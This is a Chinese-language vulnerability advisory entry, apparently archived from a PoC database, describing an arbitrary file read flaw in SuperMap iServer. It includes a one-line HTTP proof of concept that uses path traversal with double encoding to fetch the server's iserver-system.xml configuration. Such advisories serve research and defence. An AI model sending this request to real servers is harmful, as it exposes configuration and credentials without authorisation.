---
title: Supermap iServer 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: SuperMap iServer
published: '2025-05-12'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/612c26b2-3ac9-4ef4-b7de-54cc4ed56c4c
biupoc_url: https://poc.biu.life/ti/5455ONUCZhmyWLFltaHxvp9SW3mmbxxQCSbZizF_vHpGpQW1ErfEbA9-G5hKgxl3vayh6ezExQZJ39WdS33IVA3N9XI
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/Supermap%20iServer/Supermap%20iServer%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-7833.html
- https://ask.csdn.net/questions/8991610
- https://security.zone.ci/vulns/msec/307886.html
- http://ask.supermap.com/103310
- https://www.mayisafe.cn/forum-post/1617.html
- https://github.com/emadshanab/goby-poc/blob/main/FAUST-iServer-File-Read-(CVE-2021-34805).json
- https://avd.aliyun.com/detail?id=AVD-2024-1704629
---

# Supermap iServer 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5455ONUCZhmyWLFltaHxvp9SW3mmbxxQCSbZizF_vHpGpQW1ErfEbA9-G5hKgxl3vayh6ezExQZJ39WdS33IVA3N9XI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：SuperMap iServer
- **收录日期**：2025-05-12
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
GET /iserver/output/../WEB-IN%2546/iserver-system.xml HTTP/1.1
```

独立文件：[`pocs/2025/2025_supermap-iserver-任意文件读取漏洞.http`](../../pocs/2025/2025_supermap-iserver-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/612c26b2-3ac9-4ef4-b7de-54cc4ed56c4c
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/Supermap%20iServer/Supermap%20iServer%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-7833.html
- https://ask.csdn.net/questions/8991610
- https://security.zone.ci/vulns/msec/307886.html
- http://ask.supermap.com/103310
- https://www.mayisafe.cn/forum-post/1617.html
- https://github.com/emadshanab/goby-poc/blob/main/FAUST-iServer-File-Read-(CVE-2021-34805).json
- https://avd.aliyun.com/detail?id=AVD-2024-1704629
